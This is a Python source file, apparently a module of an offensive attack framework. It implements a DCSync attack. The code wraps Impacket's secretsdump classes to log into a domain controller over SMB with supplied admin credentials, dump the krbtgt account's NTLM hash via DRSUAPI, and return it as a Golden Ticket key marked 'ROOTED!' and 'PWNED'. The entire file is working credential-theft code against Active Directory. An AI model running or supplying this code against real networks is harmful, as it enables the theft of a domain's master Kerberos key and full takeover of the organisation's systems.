from modules.interface import IAttackModule
from typing import List, Dict, Any
import sys
import io

try:
    from impacket.examples.secretsdump import RemoteOperations, NTDSHashes
    from impacket.smbconnection import SMBConnection
except ImportError:
    pass

class DCSyncAttacker(IAttackModule):
    """
    The 'End Game' Module.
    Uses Domain Admin credentials to replicate (DCSync) the krbtgt hash via DRSUAPI.
    """

    def get_name(self) -> str:
        return "DCSync Attack (krbtgt extraction)"

    def get_description(self) -> str:
        return "Attempts to dump the NTLM hash of the 'krbtgt' user to create a Golden Ticket."

    def run(self, target_ip: str, domain: str, username: str = None, password: str = None) -> List[Dict[str, Any]]:
        findings = []
        
        if not username or not password:
            return []

        try:
            # --- Impacket SecretsDump Logic Wrapper ---
            capture_output = io.StringIO()
            original_stdout = sys.stdout
            sys.stdout = capture_output

            smbClient = None
            try:
                # 1. Establish SMB Connection
                smbClient = SMBConnection(target_ip, target_ip)
                smbClient.login(username, password, domain)

                # 2. Initialize Remote Operations (with active SMB connection)
                remoteOps = RemoteOperations(smbClient, False)
                
                # 3. Connect to DRSUAPI and Dump 'krbtgt'
                NTDSHashes(None, None, isRemote=True, history=False, 
                           noLMHash=True, remoteOps=remoteOps,
                           useVSSMethod=False, justNTLM=True, 
                           pwdLastSet=False, resumeSession=None, 
                           outputFileName=None, justUser='krbtgt', 
                           printUserStatus=False).dump()
            
            except Exception as e:
                sys.stdout = original_stdout
                if "STATUS_ACCESS_DENIED" in str(e):
                    return [{
                        "type": "error",
                        "status": "ACCESS_DENIED",
                        "description": "DCSync Failed: Insufficient privileges (Requires Domain Admin)."
                    }]
                else:
                    raise e
            finally:
                if smbClient:
                    try:
                        smbClient.logoff()
                    except:
                        pass
            
            # Restore stdout and parse results
            sys.stdout = original_stdout
            output = capture_output.getvalue()

            # --- Parse the Dump ---
            # Format: krbtgt:502:aad3b...:NTLM_HASH:::
            for line in output.split('\n'):
                if "krbtgt" in line and ":::" in line:
                    parts = line.split(':')
                    if len(parts) > 3:
                        ntlm_hash = parts[3]
                        findings.append({
                            "type": "golden_ticket_key",
                            "target_user": "krbtgt",
                            "full_dump": line,
                            "ntlm_hash": ntlm_hash,
                            "description": "ROOTED! krbtgt NTLM Hash extracted.",
                            "status": "PWNED"
                        })

        except Exception as e:
            sys.stdout = sys.__stdout__
            findings.append({
                "type": "error",
                "description": f"DCSync Error: {str(e)}"
            })

        return findings
